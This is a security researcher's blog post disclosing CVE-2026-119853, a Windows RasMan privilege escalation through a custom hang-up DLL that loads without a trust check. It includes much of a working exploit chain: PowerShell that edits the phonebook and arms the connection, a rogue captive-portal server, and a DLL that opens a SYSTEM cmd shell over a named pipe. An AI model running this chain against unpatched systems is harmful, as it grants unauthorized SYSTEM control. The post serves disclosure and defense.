---
layout: post
title: Escalating to SYSTEM via a RasMan VPN hang-up
subtitle: A standard user plants a DLL in their own VPN phonebook, and RasMan loads it as SYSTEM when it disconnects the VPN.
description: A standard Windows user can make RasMan load an arbitrary DLL as NT AUTHORITY\SYSTEM by abusing the custom hang-up DLL of a VPN connection. Microsoft fixed it as CVE-2026-119853 in November 2026. My report turned out to be a duplicate ¯\_(ツ)_/¯.
keywords: rasman, rasapi32, vpn, windows, privilege escalation, lpe, msrc, cve-2026-119853
author: Tijme Gommers
include_in_header: false
include_in_footer: false
show_in_post_list: true
robots: index, follow
---

**[TL;DR]** A low-privileged Windows user can load an arbitrary DLL as `SYSTEM` by abusing VPN-connection configurations through RasMan. The user plants the DLL in their own VPN "phonebook", and a captive portal makes RasMan hang up the VPN and load it. [CVE-2026-119853](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-119853){:target="_blank"}{:rel="noopener noreferrer"}, fixed by Microsoft in November 2026.

<hr>

This blog post consists of 4 chapters. The two flaws that make up the [vulnerability](#1-vulnerability), the captive portal that [triggers](#2-trigger) it, the [exploit](#3-exploit) that turns it into a SYSTEM shell, and the [disclosure](#4-disclosure) to MSRC.

### 1. Vulnerability

Remote Access Connection Manager (RasMan) allows users to configure VPN connections (and to connect/disconnect). It runs as `NT AUTHORITY\SYSTEM` inside a shared `svchost.exe`. Standard users talk to it over local RPC to manage their own connections.

A VPN entry in a phonebook (`rasphone.pbk` file) can name a custom dial DLL via `CustomRasDialDll=`. It's called phonebook due to legacy reasons by the way, from the dial-up era, when every entry held a phone number to dial 🙃... 

Every user has their own phonebook in `%APPDATA%\Microsoft\Network\Connections\Pbk\`, so every user controls that value. Of course Windows knows this is dangerous. The dial path (`DwGetCustomDllEntryPoint`) only loads the DLL if `IsTrustedCustomDll` approves it, and the list of trusted DLLs (`RasMan\Parameters\CustomDLL`) is empty by default.

#### 1.1 Loading without a trust check

The hang-up (disconnect) path does not have that check. When a connection is hung up, `rasapi32!DwCustomHangUp` reads the entry and loads whatever DLL it names.

{% highlight plain %}
rasapi32!RasHangUpW
  rasapi32!DwCustomHangUp                 (rasapi32.dll+0x67108)
    RasGetEntryPropertiesW(pbk, entry)    reads CustomRasDialDll=
    LoadLibraryExW(<CustomRasDialDll>)    (rasapi32.dll+0x67284), no IsTrustedCustomDll
    GetProcAddress("RasCustomHangUp")     and calls it
{% endhighlight %}

The dial path performs its check at `rasapi32.dll+0xc7830`. All offsets in this post are from the Windows Canary ARM64 build `10.0.26300.9818`.

There is one catch. Because the dial (connect) path *does* check it, the entry must not contain `CustomRasDialDll=` at dial time (the dial fails with error 5). So we dial a clean entry first, and add the line to the phonebook afterwards.

#### 1.2 Arming any connection

`DwCustomHangUp` only runs for connections that RasMan marks as having a custom hang-up. That mark is a counter inside RasMan, raised via `rasman!RasReferenceCustomCount` (RPC request `0x65`). Its first argument, `hconn`, should be a handle to one of the caller's own connections. However, it also accepts `0`. In that case RasMan looks the connection up by phonebook path and entry name, and never checks who owns it.

{% highlight plain %}
rasman!RasReferenceCustomCount(hconn=0, add=1, pbk, entry, NULL)   (RPC request 0x65)
  rasmans!FindConnectionFromEntry                                  (rasmans.dll+0x1c4e0)
    _stricmp on phonebook path + entry name, no ownership check
{% endhighlight %}

So any standard user can arm any connection just by naming it, including connections of other users. Combined with the missing trust check, the DLL gets loaded by whichever process hangs up the connection. If that process runs as SYSTEM, so does the DLL. Example code can be found in the [exploit](#3-exploit) section.

### 2. Trigger

We need a SYSTEM process to hang up our VPN. An admin running `rasdial <entry> /disconnect` from an elevated prompt would do, but we don't want to wait for one. RasMan can do it for us instead.

RasMan subscribes to network connectivity changes. If Windows flags the network as a captive portal without internet access, RasMan disconnects all manual VPN connections from a threadpool thread inside its own `svchost.exe` (running as `NT AUTHORITY\SYSTEM`).

{% highlight plain %}
rasmans!CNetProfileEventSink::NetworkConnectivityChanged   (rasmans.dll+0xd6830)
  rasmans!int_DisconnectManualConnections                  (rasmans.dll+0xc05b8)
    rasmans!int_DisconnectPendingConnection                (threadpool, SYSTEM)
      rasapi32!RasHangUpW
        rasapi32!DwCustomHangUp
          LoadLibraryExW(<CustomRasDialDll>)
{% endhighlight %}

Windows detects captive portals with the [Network Connectivity Status Indicator](https://learn.microsoft.com/en-us/windows-server/networking/ncsi/ncsi-overview){:target="_blank"}{:rel="noopener noreferrer"} (NCSI), which fetches `http://www.msftconnecttest.com/connecttest.txt` and checks the response. If our VPN (initiated by our exploit) is a full tunnel, that probe goes through that tunnel, and our VPN server decides the answer.

As VPN server, I used a Debian container with [strongSwan](https://www.strongswan.org/){:target="_blank"}{:rel="noopener noreferrer"}, [xl2tpd](https://github.com/xelerance/xl2tpd){:target="_blank"}{:rel="noopener noreferrer"} and [dnsmasq](https://thekelleys.org.uk/dnsmasq/doc.html){:target="_blank"}{:rel="noopener noreferrer"} for L2TP/IPsec. Besides that, it runs a tiny Python responder that answers every HTTP request with a `302`.

{% highlight python %}
class H(BaseHTTPRequestHandler):
    def _respond(self):
        self.send_response(302)
        self.send_header('Location', 'http://portal.local/login')
        self.send_header('Content-Length', '0')
        self.end_headers()
    def do_GET(self):  self._respond()
    def do_HEAD(self): self._respond()

HTTPServer(('0.0.0.0', 80), H).serve_forever()
{% endhighlight %}

Now you might start to get the idea! All HTTP and DNS traffic coming out of our tunnel is redirected to `portal.local`. That way the NCSI probe always gets our `302`, even if the client resolved `www.msftconnecttest.com` via another resolver.

{% highlight bash %}
$ iptables -t nat -A PREROUTING -i ppp+ -p tcp --dport 80 -j REDIRECT --to-ports 80
$ iptables -t nat -A PREROUTING -i ppp+ -p udp --dport 53 -j REDIRECT --to-ports 53
$ iptables -t nat -A PREROUTING -i ppp+ -p tcp --dport 53 -j REDIRECT --to-ports 53
{% endhighlight %}

Nothing is forwarded to the internet. Windows sees a captive portal and no internet, and RasMan hangs up the VPN 20 to 30 seconds after the dial. RasMan does the same on any captive-portal network the machine joins, such as hotel or airport Wi-Fi. Our rogue captive portal just allows us to trigger the privilege escalation on-demand.

### 3. Exploit

The exploit is a single PowerShell script, `pipe_shell.ps1`, plus a DLL. The script runs entirely as a standard user at Medium integrity. It takes five steps.

1. Create and dial a full-tunnel L2TP/IPsec VPN entry, without `CustomRasDialDll=`.
2. Add `CustomRasDialDll=<our DLL>` to the entry in our own phonebook.
3. Arm the connection via `RasReferenceCustomCount`.
4. Serve a named pipe for the DLL to connect back to.
5. Wait for RasMan to hang up the VPN.

#### 3.1 Script

First, we dial. [Add-VpnConnection](https://learn.microsoft.com/en-us/powershell/module/vpnclient/add-vpnconnection){:target="_blank"}{:rel="noopener noreferrer"} creates a full-tunnel entry unless `-SplitTunneling` is passed.

{% highlight powershell %}
Add-VpnConnection -Name FullVPN -ServerAddress $VpnServer -TunnelType L2tp -L2tpPsk $VpnPSK `
    -AuthenticationMethod MSChapv2 -EncryptionLevel Required -Force
rasdial FullVPN $VpnUser $VpnPass
{% endhighlight %}

Then we plant the DLL and arm the connection. `$dll` holds the full path to the DLL that matches the architecture (ARM64 or x64). `RasReferenceCustomCount` is exported by `rasman.dll`, so a P/Invoke is enough.

{% highlight powershell %}
Add-Type @"
using System; using System.Runtime.InteropServices;
public static class RM {
    [DllImport("rasman.dll", CharSet=CharSet.Ansi, SetLastError=true)]
    public static extern uint RasReferenceCustomCount(IntPtr h, int add, string pbk, string entry, IntPtr cnt);
}
"@

$pbk = [Environment]::GetFolderPath('ApplicationData') + '\Microsoft\Network\Connections\Pbk\rasphone.pbk'

# Add CustomRasDialDll= directly below the [FullVPN] header
$o = @()
foreach ($l in (Get-Content $pbk)) {
    $o += $l
    if ($l -eq '[FullVPN]') { $o += "CustomRasDialDll=$dll" }
}
$o | Set-Content $pbk

# hconn = 0, so RasMan finds the connection by phonebook path + entry name
[RM]::RasReferenceCustomCount([IntPtr]::Zero, 1, $pbk, 'FullVPN', [IntPtr]::Zero)
{% endhighlight %}

The call returns `0x0`, and the connection is armed.

Lastly, our PowerShell script (`pipe_shell.ps1`) serves the named pipe `\\.\pipe\rrsys`. The DLL will run as SYSTEM, so the pipe gets an `Everyone:FullControl` ACL to allow it to connect.

{% highlight powershell %}
$psec = New-Object System.IO.Pipes.PipeSecurity
$psec.AddAccessRule((New-Object System.IO.Pipes.PipeAccessRule('Everyone', 'FullControl', 'Allow')))
$pipe = New-Object System.IO.Pipes.NamedPipeServerStream('rrsys', 'InOut', 1, 'Byte', 'Asynchronous', 4096, 4096, $psec)
$t = $pipe.BeginWaitForConnection($null, $null)
{% endhighlight %}

Once the DLL connects, the script relays its own console to the pipe.

#### 3.2 Payload

The DLL is built with [LLVM](https://releases.llvm.org/){:target="_blank"}{:rel="noopener noreferrer"} only, without the Windows SDK and without a CRT. The real work happens in the [RasCustomHangUp](https://learn.microsoft.com/en-us/windows/win32/api/ras/nc-ras-rascustomhangupfn){:target="_blank"}{:rel="noopener noreferrer"} export, which `rasapi32` calls after loading, outside the loader lock. The DLL actually gets loaded twice: once by RasMan as SYSTEM, and once in the session of the user that owns the connection. Hence the check on the token.

{% highlight c %}
/**
 * Called by rasapi32 after loading the DLL on hang-up.
 *
 * @param LPVOID p The hang-up parameters (unused).
 * @return DWORD Always 0 (success).
 */
__declspec(dllexport) DWORD RasCustomHangUp(LPVOID p) {
    // Only the SYSTEM load connects back, the user-context load leaves the pipe alone
    if (running_as_system()) {
        spawn_system_cmd();
    }

    return 0;
}
{% endhighlight %}

The `running_as_system()` function compares the user SID of the process token with `S-1-5-18`. The `spawn_system_cmd()` function connects to `\\.\pipe\rrsys` and starts `cmd.exe` with the pipe as its stdin, stdout and stderr (a reverse shell 😉).

#### 3.3 Result

Running the script as a standard user yields a SYSTEM shell.

{% highlight plain %}
PS> whoami /groups | findstr "Label"
Mandatory Label\Medium Mandatory Level   Label  S-1-16-8192
PS> powershell -NoProfile -ExecutionPolicy Bypass -File .\pipe_shell.ps1
-- snip --
[*] armed       : RasReferenceCustomCount -> 0x0
[*] waiting for RasMan (SYSTEM) captive-portal disconnect to load the DLL...

==== SYSTEM shell connected ====  (type 'exit' to end)

C:\Windows\System32>whoami
nt authority\system
{% endhighlight %}

It doesn't always land on the first run. The disconnect depends on the NCSI probe firing over the freshly dialed tunnel, so it can take a few tries. Also, don't test it over RDP. The full tunnel takes your RDP session down with it; the exploit still completes, you just don't get to watch.

{% 
    include lightbox.html 
    image="/img/escalating-to-system-via-a-rasman-vpn-hang-up/exploit.png"
    title="The RasMan exploit running on a Windows ARM64 Canary build"
    album="exploit"
    width="3018" 
    height="1796"
%}

### 4. Disclosure

I developed the exploit on Windows 11 Insider Preview 26H2, x64 build `10.0.26300.9445` and ARM64 build `10.0.26300.9818`. Before reporting, I wanted to make sure it was not already fixed. So I also tested it on the latest ARM64 Canary build.

{% highlight plain %}
C:\> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v BuildLabEx

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion
    BuildLabEx    REG_SZ    29576.1000.arm64fre.rs_prerelease.260417-1544
{% endhighlight %}

It still worked there, so I reported it to MSRC on 3 December 2026.

MSRC marked it as a duplicate four days later. Microsoft had apparently already fixed it on 10 November 2026 as [CVE-2026-119853](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-119853){:target="_blank"}{:rel="noopener noreferrer"} (Remote Access API Elevation of Privilege Vulnerability, CVSS 7.8). Both of my 26H2 builds are below `10.0.26300.9911`, the lowest fixed build MSRC lists for 26H2. It's weird that the newest ARM64 Canary build did not contain the fix yet, more than three weeks after it shipped for all the versions listed in the advisory. The Canary channel is not on that list either. But it does explain the odd timeline below; I reported a bug that, everywhere except on my Canary box, was already fixed 🥲. 

<div class="table-responsive">
    <table class="table">
        <thead>
            <tr>
                <th>Date</th>
                <th>Activity</th>
            </tr>
        </thead>
        <tbody>
            <tr>
                <td>30 Oct 2026</td>
                <td>Microsoft reserved CVE-2026-119853.</td>
            </tr>
            <tr>
                <td>10 Nov 2026</td>
                <td>Microsoft released the fix and published the advisory.</td>
            </tr>
            <tr>
                <td>13 Nov 2026</td>
                <td>Microsoft updated an acknowledgement on the advisory.</td>
            </tr>
            <tr>
                <td>3 Dec 2026</td>
                <td>Reported the vulnerability to MSRC.<br>The latest ARM64 Canary build (29576.1000) was still vulnerable.</td>
            </tr>
            <tr>
                <td>5 Dec 2026</td>
                <td>MSRC triaged the report.</td>
            </tr>
            <tr>
                <td>7 Dec 2026</td>
                <td>MSRC marked the report as a duplicate.<br>The fix was already released and my acknowledgement was published on the CVE.</td>
            </tr>
            <tr>
                <td>16 Dec 2026</td>
                <td>Public disclosure.</td>
            </tr>
        </tbody>
    </table>
</div>

The fix is available via the November 2026 security updates. All affected products and fixed builds are listed in the [Security Update Guide](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-119853){:target="_blank"}{:rel="noopener noreferrer"}. Three weeks late, but in good company.
